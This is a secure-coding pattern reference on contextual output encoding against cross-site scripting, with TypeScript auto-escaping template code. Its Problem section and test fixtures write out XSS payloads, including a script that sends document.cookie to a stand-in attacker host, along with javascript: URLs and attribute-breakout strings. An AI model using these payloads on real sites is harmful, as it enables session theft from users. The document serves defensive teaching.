---
title: Output Encoding
slug: output-encoding
category: security
kind: pattern
summary: Encode untrusted data for the exact context it is written into (HTML text, attribute, URL, JavaScript, CSS) at the moment it is output, so an interpreter can only ever treat it as data.
aliases:
  - Contextual Output Encoding
  - Output Escaping
  - Contextual Auto-Escaping
tags:
  - xss
  - injection
  - owasp
  - web
related:
  - input-validation
  - parameterized-query
  - template-view
  - defense-in-depth
  - secure-by-default
  - sandbox
---

# Output Encoding

## Summary

Output encoding converts untrusted data into a form that the receiving interpreter (a browser's HTML parser, a URL parser, a JavaScript engine) will display or store as literal text and never execute as code. The encoding depends on the exact output context, and it happens at the point of output, not when the data arrives. It is the primary defense against [cross-site scripting](https://en.wikipedia.org/wiki/Cross-site_scripting) (XSS) and a general technique against injection into any text-based language.

## Also known as

Contextual Output Encoding, Output Escaping, Contextual Auto-Escaping (when a template engine does it for you).

## Intent

Keep the boundary between code and data intact whenever you build text for another interpreter, by transforming every untrusted value so that it cannot change the structure of the document, command, or expression it is embedded in.

## Problem

Take a store's product page that shows customer reviews. Each review has a display name, a star rating, a body, and an optional link to the reviewer's own site. The first template concatenates strings:

```typescript
const card = `<div class="review"><a href="${review.website}">${review.author}</a><p>${review.body}</p></div>`;
```

A reviewer posts a body containing `<script>fetch('https://evil.example/?c='+document.cookie)</script>`. Every shopper who opens the page now runs the attacker's script inside your origin, with access to their session, their cart, and any page they can reach. Another reviewer sets their website to `javascript:alert(document.domain)`, which runs when someone clicks the name. A third uses the display name `" onmouseover="stealCart()`, breaking out of the attribute.

The team's first reaction is to strip `<script>` tags when reviews are saved. Attackers switch to `<img src=x onerror=...>`. Then the team strips angle brackets, and a reviewer complains that "I <3 this kettle" became "I 3 this kettle". The same reviews also feed a JSON API, an email digest, and a CSV export, each of which has different dangerous characters. Filtering on input cannot know all the places data will go.

## Context and forces

- **Data and code share one channel.** HTML, SQL, shell commands, and URLs are all text where structure is marked by special characters. Any value that contains those characters can change the structure.
- **The danger depends on the context.** A double quote is harmless in HTML text and fatal inside a double-quoted attribute. A colon is harmless in a path and dangerous at the start of a URL.
- **One value goes to many outputs.** The same review body ends up in HTML, JSON, email, and CSV. Only the code that writes each output knows its rules.
- **Legitimate data contains special characters.** Names have apostrophes, reviews have ampersands and angle brackets, and you must preserve them.
- **Developers forget.** A defense that relies on remembering to call a function at every interpolation will eventually be skipped.
- **Some output must allow markup.** A rich-text editor produces HTML on purpose, and encoding it would break it.

## Solution

At the point where untrusted data is written into a structured output, apply the encoder for that exact context. The encoder replaces characters that are meaningful in the context with an inert representation: `<` becomes `&lt;` in HTML, a space becomes `%20` in a URL component, a double quote becomes `\u0022` in a JavaScript string. The interpreter decodes the representation back into the original character and treats it as data.

The main HTML contexts, following the OWASP XSS Prevention Cheat Sheet, are:

- **HTML body text**: encode `& < > " '` as [character entity references](https://en.wikipedia.org/wiki/Character_encodings_in_HTML).
- **Quoted HTML attribute values**: the same set, and always quote the attribute.
- **URL components** (a query parameter value): [percent-encode](https://en.wikipedia.org/wiki/Percent-encoding) with `encodeURIComponent`. A whole URL from a user also needs its scheme checked against an allowlist (`https:`, `mailto:`), because encoding does not make `javascript:` safe.
- **JavaScript data**: serialize to JSON and escape `<`, `>`, `&`, and the line separators U+2028 and U+2029, then read it from a non-executable `<script type="application/json">` block.
- **CSS**: avoid putting untrusted data in style contexts; when unavoidable, use a strict allowlist of values.

Some contexts are never safe for untrusted data no matter how you encode it: inside a `<script>` body as code, in event handler attributes, in tag or attribute names, and in HTML comments. Design them out.

The participants are:

- **Untrusted value**: anything that did not originate as a constant in your code, including data from your own database.
- **Output context**: the grammar position where the value lands.
- **Encoder**: a function specific to that context.
- **Renderer**: the template or builder that knows each value's context and applies the matching encoder, ideally automatically.

Output encoding is a cousin of [Parameterized Query](../parameterized-query/). Both keep data from becoming code. A parameterized query sends data on a separate channel so no encoding is needed; output encoding is what you do when no separate channel exists, because the output format is a single string. It also differs from [Input Validation](../input-validation/), which decides what data you accept, and from HTML sanitization, which deliberately keeps some markup and removes the rest.

## Structure

```mermaid
flowchart LR
    DB[(Reviews DB)] -- raw text --> R[Renderer]
    R -- text context --> E1[HTML text encoder]
    R -- attribute context --> E2[Attribute encoder]
    R -- URL context --> E3[Scheme check and URL encoder]
    R -- script data --> E4[JSON serializer with escaping]
    E1 --> Page[HTML page]
    E2 --> Page
    E3 --> Page
    E4 --> Page
    DB -- raw text --> API[JSON API serializer]
    DB -- raw text --> CSV[CSV exporter with formula escaping]
```

The database stores the original text, unchanged. Each output path applies its own encoding as it writes. The HTML renderer picks an encoder per interpolation, the JSON API relies on its serializer, and the CSV exporter guards against spreadsheet formula injection. No path assumes another one already made the data safe.

## Example

The safest approach is a template mechanism that encodes by default, so forgetting is impossible and opting out is visible. This TypeScript tagged template treats every interpolated value as untrusted text unless it is already a `SafeHtml` value produced by the same module.

```typescript
const SAFE = Symbol("SafeHtml");

export interface SafeHtml { readonly [SAFE]: true; readonly value: string }

const trusted = (value: string): SafeHtml => ({ [SAFE]: true, value });
const isSafe = (v: unknown): v is SafeHtml => typeof v === "object" && v !== null && SAFE in v;

const HTML_ESCAPES: Record<string, string> = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };

export function encodeHtml(text: string): string {
  return text.replace(/[&<>"']/g, (ch) => HTML_ESCAPES[ch]!);
}

type Interpolation = string | number | SafeHtml | readonly SafeHtml[] | null | undefined;

export function html(strings: TemplateStringsArray, ...values: Interpolation[]): SafeHtml {
  let out = strings[0]!;
  values.forEach((v, i) => {
    if (Array.isArray(v)) out += v.map((item: SafeHtml) => item.value).join("");
    else if (isSafe(v)) out += v.value;
    else if (v !== null && v !== undefined) out += encodeHtml(String(v));
    out += strings[i + 1]!;
  });
  return trusted(out);
}

// URLs from users: allowlist the scheme, then encode for the attribute.
export function safeUrl(raw: string, fallback = "#"): string {
  try {
    const url = new URL(raw);
    return url.protocol === "https:" || url.protocol === "http:" ? url.href : fallback;
  } catch {
    return fallback;
  }
}

// Data for client-side scripts: JSON in a non-executable block, with HTML-significant characters escaped.
export function jsonScript(id: string, data: unknown): SafeHtml {
  const json = JSON.stringify(data)
    .replace(/</g, "\\u003c").replace(/>/g, "\\u003e").replace(/&/g, "\\u0026")
    .replace(/\u2028/g, "\\u2028").replace(/\u2029/g, "\\u2029");
  return trusted(`<script type="application/json" id="${encodeHtml(id)}">${json}</script>`);
}
```

The review page now reads like ordinary templating. Every value is encoded unless a programmer deliberately passes a `SafeHtml`, and the only way to get one is through `html` or `jsonScript`. The URL returned by `safeUrl` is still a plain string, so `html` encodes it for the attribute as well.

```typescript
interface Review { id: string; author: string; rating: 1 | 2 | 3 | 4 | 5; body: string; website?: string }

function reviewCard(r: Review): SafeHtml {
  const name = r.website
    ? html`<a href="${safeUrl(r.website)}" rel="nofollow ugc noopener">${r.author}</a>`
    : html`<span>${r.author}</span>`;
  return html`<article class="review" data-review-id="${r.id}">
    <header>${name} rated it ${r.rating} of 5</header>
    <p>${r.body}</p>
  </article>`;
}

function reviewsSection(productSku: string, reviews: Review[]): string {
  return html`<section aria-label="Reviews for ${productSku}">
    ${reviews.map(reviewCard)}
    ${jsonScript("review-data", { sku: productSku, count: reviews.length })}
  </section>`.value;
}

const page = reviewsSection("KETTLE-01", [
  { id: "r1", author: "Dana O'Neil", rating: 5, body: "I <3 this kettle & so does my cat", website: "https://dana.example" },
  { id: "r2", author: "\" onmouseover=\"stealCart()", rating: 1, body: "<img src=x onerror=alert(1)>", website: "javascript:alert(1)" },
]);
// The second review renders as harmless visible text, and its link points to "#".
```

On the client, read the JSON with `JSON.parse(document.getElementById("review-data")!.textContent!)` and insert text with `textContent`, never `innerHTML`. DOM APIs such as `textContent` and `setAttribute` (for ordinary, non-URL attributes) are safe sinks that need no manual encoding.

## When to use

- Whenever you build HTML, XML, URLs, CSS, or JavaScript that includes any value not written as a literal in your source code.
- When rendering data from your own database. Stored data came from users at some point, and stored XSS is the most damaging kind.
- When generating emails, PDFs from HTML, Markdown, LDAP filters, CSV files, or log lines that another tool will parse.
- When choosing a template engine or UI framework. Pick one that encodes by default and makes raw output conspicuous.
- When a value moves from one context to another, such as a URL embedded inside an attribute, which needs layered encoding in the right order.

## When to not use

- For SQL. Use [Parameterized Query](../parameterized-query/); escaping SQL strings by hand is fragile and depends on the database's character set and settings.
- For shell commands where you can avoid the shell. Pass an argument array to the process API instead of escaping a command string.
- At input time. Encoding on the way in corrupts stored data, encodes for one context while the data goes to many, and leads to double encoding (`&amp;amp;`).
- For user-supplied rich HTML you mean to render as HTML. Use an HTML sanitizer that parses the markup and keeps only allowed elements and attributes, or render it in a [Sandbox](../sandbox/) such as a sandboxed iframe.
- In places where the DOM or a framework already treats values as text (`textContent`, React's JSX text children). Encoding again produces visible entity codes.

## Trade-offs

| Pros | Cons |
| --- | --- |
| Neutralizes injection at the only point that knows the context | Each context has its own rules, and picking the wrong encoder is a silent bug |
| Preserves the original data exactly in storage | Every output path must apply it; one forgotten path is a hole |
| Auto-escaping templates make the safe path the default | Raw-output escape hatches get overused for convenience |
| Works for data from any source, including your own database | Nested contexts (a URL in an attribute in a script) are easy to get wrong |
| Cheap at run time | Does not help with intentionally allowed markup; sanitization is a different tool |

The central tension is between convenience and correctness at the moment of output. Manual encoding is flexible and fails the first time someone forgets. Automatic, contextual encoding is safe by default and sometimes frustrating when you need raw output. Favor the automatic kind, make the escape hatch loud (React names it `dangerouslySetInnerHTML` for a reason), and review every use of it.

## Implementation notes

- **Prefer contextual auto-escaping.** Engines that parse the template and infer each interpolation's context (Go's `html/template`, Google's Closure Templates) catch mistakes that a single HTML encoder misses.
- **Always quote attributes.** Unquoted attribute values can be broken by a space, which an entity encoder for quoted attributes does not escape.
- **Validate URL schemes.** `encodeURIComponent` encodes a component; it does nothing to stop a `javascript:` URL. Parse the URL and allowlist schemes.
- **Encode exactly once.** Keep data raw in storage and encode at output. If you see `&amp;amp;`, someone encoded twice.
- **Mind CSV.** Values starting with `=`, `+`, `-`, or `@` can run as spreadsheet formulas. Prefix them with a single quote or otherwise neutralize them in exports.
- **Add a browser backstop.** A strict [Content Security Policy](https://en.wikipedia.org/wiki/Content_Security_Policy) and the Trusted Types API limit the damage when encoding is missed. They are a second layer, not a replacement.
- **Test with hostile fixtures.** Keep a set of nasty strings (quotes, angle brackets, `javascript:` URLs, U+2028) and render every template with them in tests.

## Known uses

- React, Angular, Vue, and Svelte treat interpolated values as text by default and require an explicit, conspicuously named API to insert raw HTML.
- Go's `html/template` package performs contextual auto-escaping, choosing HTML, attribute, URL, JavaScript, or CSS encoding per interpolation.
- Jinja2 (when autoescaping is enabled, as Flask does for HTML templates), Twig, ERB in Ruby on Rails, and Razor in ASP.NET Core escape output by default.
- The OWASP Java Encoder project provides context-specific encoders for Java applications.
- Chromium-based browsers implement Trusted Types, which makes dangerous DOM sinks such as `innerHTML` reject plain strings when the policy is enforced.

## Related patterns

- [Input Validation](../input-validation/): narrows what enters; output encoding neutralizes what leaves. You need both, and neither replaces the other.
- [Parameterized Query](../parameterized-query/): the same goal for databases, achieved with a separate data channel instead of encoding.
- [Template View](../template-view/): the presentation pattern where auto-escaping belongs.
- [Secure by Default](../secure-by-default/): auto-escaping templates are the textbook case.
- [Defense in Depth](../defense-in-depth/): pair encoding with Content Security Policy and HTTP-only cookies.
- [Sandbox](../sandbox/): the alternative when you must render untrusted markup as markup.

## References and further reading

- OWASP Cheat Sheet Series, "Cross Site Scripting Prevention Cheat Sheet". <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- OWASP Cheat Sheet Series, "DOM based XSS Prevention Cheat Sheet". <https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html>
- MITRE, "CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')". <https://cwe.mitre.org/data/definitions/79.html>
- MITRE, "CWE-116: Improper Encoding or Escaping of Output". <https://cwe.mitre.org/data/definitions/116.html>
- MDN Web Docs, "Trusted Types API". <https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API>
- MDN Web Docs, "Content-Security-Policy". <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy>
- Tim Berners-Lee, Roy Fielding, and Larry Masinter, "Uniform Resource Identifier (URI): Generic Syntax", RFC 3986, 2005. <https://www.rfc-editor.org/rfc/rfc3986>
- Michal Zalewski, *The Tangled Web: A Guide to Securing Modern Web Applications*, No Starch Press, 2011.
- Wikipedia, "Cross-site scripting". <https://en.wikipedia.org/wiki/Cross-site_scripting>
